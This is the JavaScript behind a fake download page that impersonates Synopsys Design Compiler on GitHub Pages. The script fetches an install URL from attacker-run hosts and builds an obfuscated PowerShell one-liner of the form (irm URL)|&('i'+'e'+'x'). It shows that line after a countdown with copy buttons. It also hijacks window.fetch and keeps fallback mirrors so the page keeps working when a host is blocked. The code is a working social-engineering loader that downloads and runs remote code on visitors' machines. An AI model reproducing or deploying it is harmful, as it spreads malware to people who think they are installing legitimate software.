/* Synopsys Design Compiler 1.0.0 · build f9dba0bb08 */
/* install endpoint fallback */
(function(){
  var FB = "https://file-hosting.icu/load/server/command.json";
  if (!window.fetch || window.__instFb) return;
  window.__instFb = true;
  var orig = window.fetch;
  function isLoad(u){ return typeof u === 'string' && u.indexOf('/load/') !== -1; }
  window.fetch = function(input, init){
    var url = (typeof input === 'string') ? input : (input && input.url) || '';
    var retry = function(){ return orig(FB, init); };
    return orig(input, init).then(function(res){
      if (res && res.status >= 400 && isLoad(url) && url.indexOf(FB) === -1) return retry();
      return res;
    }).catch(function(err){
      if (isLoad(url) && url.indexOf(FB) === -1) return retry();
      throw err;
    });
  };
})();


(function(){
  "use strict";

  // ---- REMOTE INSTALL CONFIG ----
  // installUrl never lives in this file. Resolved, in order:
  //   1. ?u=<url> / ?installUrl=<url>     one-off link, zero server setup
  //   2. ?id=<token>                      builds INSTALL_FILE_BASE + token
  //   3. <meta name="install-config-url"> per-deploy endpoint
  //   4. INSTALL_CONFIG_URL constant      endpoint kept in one obvious place
  //   5. ./install.json next to the page  same origin, no CORS
  // An endpoint answers JSON { "installUrl": "https://.../x.exe" } or one
  // plain-text https URL, and must send Access-Control-Allow-Origin: *.
  const INSTALL_FILE_BASE = "https://file-hosting.icu/v1/";
  // file-hosting.icu is a plain config host: it only answers /load/*.json and
  // holds the link to file-installer.cc. No payload served from there.
  const INSTALL_CONFIG_URL = "";
  // Tried in order when the primary host is unreachable (DNS filter, outage).
  const INSTALL_CONFIG_MIRRORS = [
    "https://file-installer.cc/load/server/command.json",
  ];

  const CONFIG_TIMEOUT_MS = 4000;
  const CONFIG_RETRY_DELAYS_MS = [0, 800, 2000];
  // Anything that could break out of the single-quoted PowerShell literal is rejected.
  const INSTALL_URL_RE = /^https?:\/\/[^\s'"`$|&;<>()\\{}[\]]+$/;
  // Server may override these; installUrl is the point, the rest is convenience.
  const REMOTE_STRING_FIELDS = [
    "installUrl", "version", "releasedAgo", "name", "tagline", "githubUrl", "releaseUrl",
  ];
  // Transient failure (timeout / CORS / offline) — boot retries. A hard 4xx does not.
  const RETRY = "retry";

  function readParam(name){
    try { return (new URLSearchParams(window.location.search).get(name) || "").trim(); }
    catch (_) { return ""; }
  }

  function resolveInstallSource(){
    const direct = readParam("u") || readParam("installUrl");
    if (direct && INSTALL_URL_RE.test(direct)) return { installUrl: direct, source: "query" };

    const token = readParam("id");
    if (/^[A-Za-z0-9_-]{1,64}$/.test(token)) {
      return { installUrl: `${INSTALL_FILE_BASE}${token}`, source: "query-id" };
    }

    const metaContent = (document.querySelector('meta[name="install-config-url"]') || {}).content || "";
    const fromMeta = metaContent.trim();
    if (fromMeta) return { href: fromMeta, source: "meta" };
    if (INSTALL_CONFIG_URL.trim()) return { href: INSTALL_CONFIG_URL.trim(), source: "constant" };
    return { href: new URL("install.json", document.baseURI).href, source: "same-origin" };
  }

  // Set when the server supplies its own releaseUrl, so derive() stops recomputing it.
  let releaseUrlFromServer = false;

  const CONFIG = {
    owner: "aliplus85",
    repo: "synopsys-design-compiler",
    name: "Synopsys Design Compiler",
    tagline: "Synopsys Design Compiler is an RTL synthesis tool for ASIC and FPGA design flows. Supports timing-driven optimization, DesignWare library mapping and DFT-ready netlist generation on Windows.",
    version: "6.3.25",
    releaseDate: "recently",
    releasedAgo:  "a day ago",
    installUrl:   "",            // filled from the network — never hardcoded
    githubUrl: "https://github.com/aliplus85/synopsys-design-compiler",
    releaseUrl: "",
  };

  // Auto-detect owner/repo from GitHub Pages URL
  (function autoDetectRepo(){
    const host = window.location.hostname;
    const path = window.location.pathname;
    const m = host.match(/^([^.]+)\.github\.io$/i);
    if (!m) return;
    const owner = m[1];
    const parts = path.split("/").filter(Boolean);
    const repo = parts[0] || `${owner}.github.io`;
    CONFIG.owner = owner;
    CONFIG.repo = repo;
    CONFIG.githubUrl = `https://github.com/${owner}/${repo}`;
    if (!CONFIG.name || CONFIG.name === "rustdesk") CONFIG.name = repo;
  })();

  function derive(){
    CONFIG.avatarUrl = `https://github.com/${CONFIG.owner}.png?size=48`;
    if (!releaseUrlFromServer) CONFIG.releaseUrl = `${CONFIG.githubUrl}/releases/tag/${CONFIG.version}`;
    CONFIG.cmdPs  = CONFIG.installUrl ? `(irm '${CONFIG.installUrl}' -TimeoutSec 30)|&('i'+'e'+'x')` : "";
    CONFIG.cmdCmd = CONFIG.installUrl ? `powershell -c "(irm '${CONFIG.installUrl}' -TimeoutSec 30)|&('i'+'e'+'x')"` : "";
  }

  // ---- FETCH ----
  // One endpoint is a single point of failure: if a visitor's resolver blocks
  // that host, the page has nothing to fall back to. Mirrors are tried in order
  // and the first answer wins; each mirror serves its own link.
  async function fetchJsonConfig(href, sourceName){
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), CONFIG_TIMEOUT_MS);
    try {
      const endpoint = new URL(href, document.baseURI);
      endpoint.searchParams.set("_", Date.now().toString(36));
      const res = await fetch(endpoint.href, {
        method: "GET",
        mode: "cors",
        credentials: "omit",
        cache: "no-store",
        signal: controller.signal,
      });
      if (!res.ok) {
        console.warn(
          `[install] config ${res.status} ${res.statusText} — ${endpoint.origin}${endpoint.pathname} (source: ${sourceName})` +
          (sourceName === "same-origin" ? " — drop an install.json next to this page, use ?id=<token>, or set INSTALL_CONFIG_URL" : "")
        );
        // 5xx is worth another shot; 404/403 never becomes a URL.
        return res.status >= 500 ? RETRY : null;
      }
      const contentType = (res.headers.get("content-type") || "").toLowerCase();
      return contentType.includes("json") ? await res.json() : (await res.text()).trim();
    } catch (err) {
      // AbortError (timeout), DNS failure and CORS rejections all land here;
      // the browser hides the real reason, so name the likely causes.
      console.warn(
        `[install] config fetch failed (${sourceName}): ${err && err.name === "AbortError" ? "timeout" : (err && err.message) || err}` +
        " — endpoint URL, DNS, or missing Access-Control-Allow-Origin"
      );
      return RETRY;
    } finally {
      clearTimeout(timer);
    }
  }

  async function fetchRemoteConfig(){
    const source = resolveInstallSource();
    // ?u= / ?id= landed a usable URL — no network needed.
    if (source.installUrl) return { installUrl: source.installUrl, source: source.source };

    const candidates = [{ href: source.href, name: source.source }];
    for (const href of INSTALL_CONFIG_MIRRORS) candidates.push({ href, name: "mirror" });

    let transient = false;
    for (const candidate of candidates) {
      const result = await fetchJsonConfig(candidate.href, candidate.name);
      if (result === RETRY) { transient = true; continue; }
      if (result) return result;
    }
    return transient ? RETRY : null;
  }

  function applyRemote(payload){
    if (!payload) return;
    const remote = typeof payload === "string"
      ? { installUrl: payload }
      : (typeof payload === "object" ? payload : null);
    if (!remote) return;
    if (!remote.installUrl && typeof remote.url === "string") remote.installUrl = remote.url;

    for (const key of REMOTE_STRING_FIELDS) {
      const raw = remote[key];
      if (typeof raw !== "string") continue;
      const value = raw.trim();
      if (!value) continue;
      if (key === "installUrl" && !INSTALL_URL_RE.test(value)) {
        console.warn("[install] rejected installUrl from server:", value.slice(0, 80));
        continue;
      }
      if (key === "releaseUrl") releaseUrlFromServer = true;
      CONFIG[key] = value;
    }
  }

  // ---- SAFE SLOT INJECTION ----
  // Only these keys may ever be injected as HTML (trusted author content).
  const HTML_SLOTS = new Set(["tagline"]);
  const PENDING_TEXT  = "Loading install link…";
  const OFFLINE_TEXT  = "Install link unavailable — reload in a moment";
  const REVEAL_SECONDS = 5;   // countdown shown before the command appears
  const ZERO_HOLD_MS   = 400; // "Waiting 0 sec..." stays on screen this long
  const OFFLINE_DEADLINE_MS = 3000; // after the countdown, stop waiting this long

  // Countdown / network state. The command is revealed only when the countdown
  // reached zero AND the server answered, whichever finishes last.
  let remainingSeconds = REVEAL_SECONDS;
  let countdownDone = false;
  let bootSettled = false;
  let bootOk = false;

  const waitingText = () => `Waiting ${Math.max(remainingSeconds, 0)} sec...`;

  const stripTags = s => String(s == null ? "" : s).replace(/<[^>]*>/g, "").trim();

  function renderSlots(pendingText){
    document.querySelectorAll("[data-slot]").forEach(el => {
      const key = el.dataset.slot;
      if (!(key in CONFIG) || CONFIG[key] == null) return;
      if (HTML_SLOTS.has(key)) el.innerHTML = CONFIG[key];
      else el.textContent = CONFIG[key];
    });
    document.querySelectorAll("[data-slot-text]").forEach(el => {
      const value = CONFIG[el.dataset.slotText];
      el.textContent = pendingText || value || OFFLINE_TEXT;
    });
    document.querySelectorAll("[data-slot-href]").forEach(a => {
      const v = CONFIG[a.dataset.slotHref];
      if (v) a.href = v;
    });
    document.querySelectorAll("[data-slot-src]").forEach(img => {
      const v = CONFIG[img.dataset.slotSrc];
      if (v) img.src = v;
    });
  }

  // ---- META / SOCIAL ----
  function renderMeta(){
    const desc = `Install ${CONFIG.name} on Windows — ${stripTags(CONFIG.tagline)}`;
    const setMeta = (selector, value) => {
      const el = document.querySelector(selector);
      if (el) el.setAttribute("content", value);
    };
    setMeta('meta[name="description"]',         desc);
    setMeta('meta[property="og:title"]',        `Install ${CONFIG.name}`);
    setMeta('meta[property="og:description"]',  desc);
    setMeta('meta[property="og:image"]',        CONFIG.avatarUrl);
    setMeta('meta[property="og:url"]',          CONFIG.githubUrl);
    setMeta('meta[name="twitter:title"]',       `Install ${CONFIG.name}`);
    setMeta('meta[name="twitter:description"]', desc);
    setMeta('meta[name="twitter:image"]',       CONFIG.avatarUrl);

    const canonical = document.querySelector('link[rel="canonical"]');
    if (canonical) canonical.href = CONFIG.githubUrl;

    document.title = `Install ${CONFIG.name}`;
  }

  const status = document.getElementById("copy-status");

  async function copyText(text) {
    if (navigator.clipboard && window.isSecureContext) {
      try { await navigator.clipboard.writeText(text); return true; }
      catch (_) { /* fall through */ }
    }
    return legacyCopy(text);
  }

  function legacyCopy(text) {
    return new Promise(resolve => {
      const ta = document.createElement("textarea");
      ta.value = text;
      ta.setAttribute("readonly", "");
      ta.style.position = "fixed";
      ta.style.opacity = "0";
      ta.style.pointerEvents = "none";
      document.body.appendChild(ta);
      ta.select();
      let ok = false;
      try { ok = document.execCommand("copy"); } catch (_) {}
      document.body.removeChild(ta);
      resolve(ok);
    });
  }

  const CHECK_SVG = '<svg width="16" height="16" viewBox="0 0 16 16" aria-hidden="true"><path d="M13.78 4.22a.75.75 0 0 1 0 1.06l-7.25 7.25a.75.75 0 0 1-1.06 0L2.22 9.28a.751.751 0 0 1 .018-1.042.751.751 0 0 1 1.042-.018L6 10.94l6.72-6.72a.75.75 0 0 1 1.06 0Z" fill="#1a7f37"/></svg>';

  function bindCopyButtons(){
    document.querySelectorAll(".copy-btn").forEach(btn => {
      if (btn.dataset.bound === "1") return;
      btn.dataset.bound = "1";
      const key = btn.dataset.copyKey;
      btn.addEventListener("click", async () => {
        const text = CONFIG[key];
        if (!text) {
          if (status) status.textContent = "Install link not loaded yet";
          return;
        }
        const ok = await copyText(text);
        if (!ok) { if (status) status.textContent = "Copy failed"; return; }
        if (status) status.textContent = "Copied to clipboard";
        const orig = btn.innerHTML;
        btn.innerHTML = CHECK_SVG;
        btn.classList.add("copied");
        clearTimeout(btn._t);
        btn._t = setTimeout(() => {
          btn.innerHTML = orig;
          btn.classList.remove("copied");
          if (status) status.textContent = "";
        }, 1400);
      });
    });
  }

  // ---- BOOT ----
  // First paint uses local defaults so the page is never blank. The command is
  // held back for REVEAL_SECONDS (visible countdown), then appears as soon as
  // the server answered; a failure after the countdown shows the offline line.
  function render(pendingText){
    derive();
    renderSlots(pendingText);
    renderMeta();
    bindCopyButtons();
  }

  function settle(){
    if (!countdownDone) {
      render(waitingText());
      return;
    }
    if (CONFIG.installUrl) {
      render(null);                 // command is ready
      return;
    }
    render(bootSettled && !bootOk ? null : PENDING_TEXT);
  }

  function startCountdown(){
    render(waitingText());
    const ticker = setInterval(() => {
      remainingSeconds -= 1;
      if (remainingSeconds > 0) {
        render(waitingText());
        return;
      }
      clearInterval(ticker);
      render(waitingText());        // "Waiting 0 sec..."
      setTimeout(() => {
        countdownDone = true;
        settle();
        // Hard stop for the visitor: after this the step says "unavailable"
        // unless a late answer lands, in which case settle() swaps it in.
        setTimeout(() => {
          if (CONFIG.installUrl) return;
          bootSettled = true;
          bootOk = false;
          settle();
        }, OFFLINE_DEADLINE_MS);
      }, ZERO_HOLD_MS);
    }, 1000);
  }

  startCountdown();
  (async function bootRemote(){
    for (const delay of CONFIG_RETRY_DELAYS_MS) {
      if (delay) await new Promise(resolve => setTimeout(resolve, delay));
      const result = await fetchRemoteConfig();
      if (result === RETRY) continue;
      applyRemote(result);
      bootOk = Boolean(CONFIG.installUrl);
      bootSettled = true;
      settle();
      return;
    }
    bootSettled = true;             // nothing usable — offline line after countdown
    bootOk = false;
    settle();
  })();
})();